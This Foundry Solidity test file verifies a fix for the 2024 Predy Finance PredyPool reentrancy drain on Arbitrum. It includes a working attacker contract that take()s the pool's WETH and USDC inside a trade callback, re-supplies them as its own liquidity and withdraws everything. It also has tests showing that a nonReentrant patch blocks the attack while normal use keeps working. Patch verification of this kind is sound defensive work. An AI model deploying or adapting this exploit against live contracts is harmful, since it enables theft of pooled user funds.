// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Predy Finance PredyPool drain (Arbitrum, May 2024).
//
// The fix (patch/fix.diff) is the reentrancy part of Predy's post-incident commit
// 648cd9f (predyprotocol/predyx): trade() gets the same `nonReentrant` modifier that
// supply() and withdraw() already have. A trade callback can then no longer supply()
// the tokens it just take()-ed back into the pool as LP liquidity.
// The patched runtime in patch/runtime/<address>.hex is the patched PredyPool source
// compiled with the on-chain implementation's exact settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. The PredyPool proxy delegatecalls into that implementation.
//
// Run: _shared/run_poc.sh 2024-05-PredyFinance_exp --match-path test/PredyFinance_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

library PatchAddPairLogic {
    struct AddPairParams {
        address marginId;
        address poolOwner;
        address uniswapPool;
        address priceFeed;
        bool whitelistEnabled;
        uint8 fee;
        PatchPerp.AssetRiskParams assetRiskParams;
        PatchIRM.IRMParams quoteIrmParams;
        PatchIRM.IRMParams baseIrmParams;
    }
}

library PatchPerp {
    struct AssetRiskParams {
        uint128 riskRatio;
        uint128 debtRiskRatio;
        int24 rangeSize;
        int24 rebalanceThreshold;
        uint64 minSlippage;
        uint64 maxSlippage;
    }
}

library PatchIRM {
    struct IRMParams {
        uint256 baseRate;
        uint256 kinkRate;
        uint256 slope1;
        uint256 slope2;
    }
}

interface IPredyPoolLike {
    struct TradeParams {
        uint256 pairId;
        uint256 vaultId;
        int256 tradeAmount;
        int256 tradeAmountSqrt;
        bytes extraData;
    }

    struct Payoff {
        int256 perpEntryUpdate;
        int256 sqrtEntryUpdate;
        int256 sqrtRebalanceEntryUpdateUnderlying;
        int256 sqrtRebalanceEntryUpdateStable;
        int256 perpPayoff;
        int256 sqrtPayoff;
    }

    struct TradeResult {
        Payoff payoff;
        uint256 vaultId;
        int256 fee;
        int256 minMargin;
        int256 averagePrice;
        uint256 sqrtTwap;
        uint256 sqrtPrice;
    }

    function registerPair(PatchAddPairLogic.AddPairParams memory addPairParam) external returns (uint256);
    function trade(TradeParams memory tradeParams, bytes memory settlementData)
        external
        returns (TradeResult memory tradeResult);
    function take(bool isQuoteAsset, address to, uint256 amount) external;
    function supply(uint256 pairId, bool isQuoteAsset, uint256 supplyAmount)
        external
        returns (uint256 finalSuppliedAmount);
    function withdraw(uint256 pairId, bool isQuoteAsset, uint256 withdrawAmount)
        external
        returns (uint256 finalBurnAmount, uint256 finalWithdrawAmount);
}

address constant USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
address constant UNISWAP_POOL = 0xC6962004f452bE9203591991D15f6b388e09E8D0;
IPredyPoolLike constant POOL = IPredyPoolLike(0x9215748657319B17fecb2b5D086A3147BFBC8613);

/// Registers a WETH/USDC pair exactly as the PoC does (the caller is pool owner and price feed).
function _registerPair(address owner) returns (uint256) {
    return POOL.registerPair(
        PatchAddPairLogic.AddPairParams({
            marginId: WETH,
            poolOwner: owner,
            uniswapPool: UNISWAP_POOL,
            priceFeed: owner,
            whitelistEnabled: false,
            fee: 0,
            assetRiskParams: PatchPerp.AssetRiskParams({
                riskRatio: 100_000_001,
                debtRiskRatio: 0,
                rangeSize: 1000,
                rebalanceThreshold: 500,
                minSlippage: 1_005_000,
                maxSlippage: 1_050_000
            }),
            quoteIrmParams: PatchIRM.IRMParams({
                baseRate: 10_000_000_000_000_000,
                kinkRate: 900_000_000_000_000_000,
                slope1: 500_000_000_000_000_000,
                slope2: 1_000_000_000_000_000_000
            }),
            baseIrmParams: PatchIRM.IRMParams({
                baseRate: 10_000_000_000_000_000,
                kinkRate: 900_000_000_000_000_000,
                slope1: 500_000_000_000_000_000,
                slope2: 1_000_000_000_000_000_000
            })
        })
    );
}

/// The DeFiHackLabs attack from test/PredyFinance_exp.sol (run inline by the test contract
/// there), moved into its own contract so it can run against both versions.
contract PredyAttacker {
    function run() external {
        IERC20Like(USDC).approve(address(POOL), type(uint256).max);
        IERC20Like(WETH).approve(address(POOL), type(uint256).max);

        uint256 pairId = _registerPair(address(this));

        IPredyPoolLike.TradeParams memory tradeParams =
            IPredyPoolLike.TradeParams({pairId: pairId, vaultId: 0, tradeAmount: 0, tradeAmountSqrt: 0, extraData: ""});
        POOL.trade(tradeParams, "");

        POOL.withdraw(pairId, true, IERC20Like(WETH).balanceOf(address(POOL)));
        POOL.withdraw(pairId, false, IERC20Like(USDC).balanceOf(address(POOL)));
    }

    function predyTradeAfterCallback(IPredyPoolLike.TradeParams memory tradeParams, IPredyPoolLike.TradeResult memory)
        external
    {
        POOL.take(true, address(this), IERC20Like(WETH).balanceOf(address(POOL)));
        POOL.supply(tradeParams.pairId, true, IERC20Like(WETH).balanceOf(address(this)));

        POOL.take(false, address(this), IERC20Like(USDC).balanceOf(address(POOL)));
        POOL.supply(tradeParams.pairId, false, IERC20Like(USDC).balanceOf(address(this)));
    }

    function getSqrtPrice() external pure returns (uint256) {
        return 40_000_000_000;
    }
}

/// An honest trader: its callback borrows the pool's tokens through take() and returns
/// them in full before the lock closes (the flash-accounting pattern trade() exists for).
contract HonestLocker {
    uint256 public lastTaken;

    function tradeAndRepay(uint256 pairId) external {
        POOL.trade(
            IPredyPoolLike.TradeParams({pairId: pairId, vaultId: 0, tradeAmount: 0, tradeAmountSqrt: 0, extraData: ""}),
            ""
        );
    }

    function predyTradeAfterCallback(IPredyPoolLike.TradeParams memory, IPredyPoolLike.TradeResult memory) external {
        uint256 amount = IERC20Like(WETH).balanceOf(address(POOL)) / 2;
        POOL.take(true, address(this), amount);
        lastTaken = amount;
        IERC20Like(WETH).transfer(address(POOL), amount); // repay before finalizeLock()
    }

    function getSqrtPrice() external pure returns (uint256) {
        return 40_000_000_000;
    }
}

contract PredyFinancePatchTest is Test {
    address constant IMPL = 0x7b8b944AB2f24C829504a7a6D70fce5298f2147c; // PredyPool implementation
    string constant PATCHED_RUNTIME = "patch/runtime/0x7b8b944ab2f24c829504a7a6d70fce5298f2147c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 211_107_441);
        // anvil_state.json holds a one-byte `0x00` placeholder at the two addresses where
        // registerPair() CREATEs the new pair's supply tokens (WETH-bond, USDC-bond), which
        // makes that CREATE collide (the original testExploit fails on it). At the fork block
        // nothing is deployed there; clear the placeholders so registerPair() works.
        vm.etch(0x3Dd636919d4180B59d9225370CB84F1BA849aba2, "");
        vm.etch(0x0b9F4DFb6eB2A8c2F26E98C4538422E6b8C4599F, "");
        vm.label(address(POOL), "PredyPool (proxy)");
        vm.label(IMPL, "PredyPool implementation");
        vm.label(WETH, "WETH");
        vm.label(USDC, "USDC");
    }

    function _applyPatch() internal {
        vm.etch(IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The test contract is the price feed of the pairs it registers (as the PoC's attacker is).
    function getSqrtPrice() external pure returns (uint256) {
        return 40_000_000_000;
    }

    function _bal(address token, address who) internal view returns (uint256) {
        return IERC20Like(token).balanceOf(who);
    }

    /// Control: on the original implementation the attack drains the pool's WETH and USDC.
    function test_vulnerable_poolDrained() public {
        uint256 poolWeth = _bal(WETH, address(POOL));
        uint256 poolUsdc = _bal(USDC, address(POOL));
        PredyAttacker attacker = new PredyAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker WETH", _bal(WETH, address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC", _bal(USDC, address(attacker)), 6);
        assertEq(_bal(WETH, address(attacker)), poolWeth, "attacker took the pool's WETH");
        assertEq(_bal(USDC, address(attacker)), poolUsdc, "attacker took the pool's USDC");
        assertEq(_bal(WETH, address(POOL)), 0, "pool WETH drained");
        assertEq(_bal(USDC, address(POOL)), 0, "pool USDC drained");
    }

    /// Patched: the same attack reverts when the callback re-supplies the taken WETH;
    /// the pool keeps every token.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolWeth = _bal(WETH, address(POOL));
        uint256 poolUsdc = _bal(USDC, address(POOL));
        PredyAttacker attacker = new PredyAttacker();

        vm.expectRevert(bytes("ReentrancyGuard: reentrant call"));
        attacker.run();

        emit log_named_decimal_uint("patched: pool WETH", _bal(WETH, address(POOL)), 18);
        emit log_named_decimal_uint("patched: pool USDC", _bal(USDC, address(POOL)), 6);
        assertEq(_bal(WETH, address(POOL)), poolWeth, "pool keeps its WETH");
        assertEq(_bal(USDC, address(POOL)), poolUsdc, "pool keeps its USDC");
        assertEq(_bal(WETH, address(attacker)), 0, "attacker gets no WETH");
        assertEq(_bal(USDC, address(attacker)), 0, "attacker gets no USDC");
    }

    /// The patch keeps liquidity provision working: an LP supplies to a pair and withdraws
    /// everything back, outside any trade.
    function test_patched_supplyAndWithdrawStillWork() public {
        _applyPatch();
        uint256 pairId = _registerPair(address(this));
        address lp = makeAddr("lp");
        deal(WETH, lp, 10 ether);
        uint256 poolBefore = _bal(WETH, address(POOL));

        vm.startPrank(lp);
        IERC20Like(WETH).approve(address(POOL), type(uint256).max);
        POOL.supply(pairId, true, 10 ether);
        assertEq(_bal(WETH, lp), 0, "LP deposited");
        assertEq(_bal(WETH, address(POOL)), poolBefore + 10 ether, "pool received the deposit");
        (, uint256 withdrawn) = POOL.withdraw(pairId, true, 10 ether);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: LP withdrew WETH", withdrawn, 18);
        assertEq(withdrawn, 10 ether, "LP gets the full deposit back");
        assertEq(_bal(WETH, lp), 10 ether, "LP balance restored");
        assertEq(_bal(WETH, address(POOL)), poolBefore, "pool back to its prior balance");
    }

    /// The patch keeps the trade lock working: a locker may still take() pool tokens inside
    /// its trade callback as long as it returns them before the lock closes.
    function test_patched_tradeCallbackTakeAndRepayStillWorks() public {
        _applyPatch();
        uint256 pairId = _registerPair(address(this));
        uint256 poolBefore = _bal(WETH, address(POOL));
        HonestLocker trader = new HonestLocker();

        trader.tradeAndRepay(pairId);

        emit log_named_decimal_uint("patched: WETH taken and repaid in the callback", trader.lastTaken(), 18);
        assertGt(trader.lastTaken(), 0, "callback took pool WETH");
        assertEq(_bal(WETH, address(POOL)), poolBefore, "pool balance unchanged after the trade");
        assertEq(_bal(WETH, address(trader)), 0, "trader keeps nothing");
    }
}
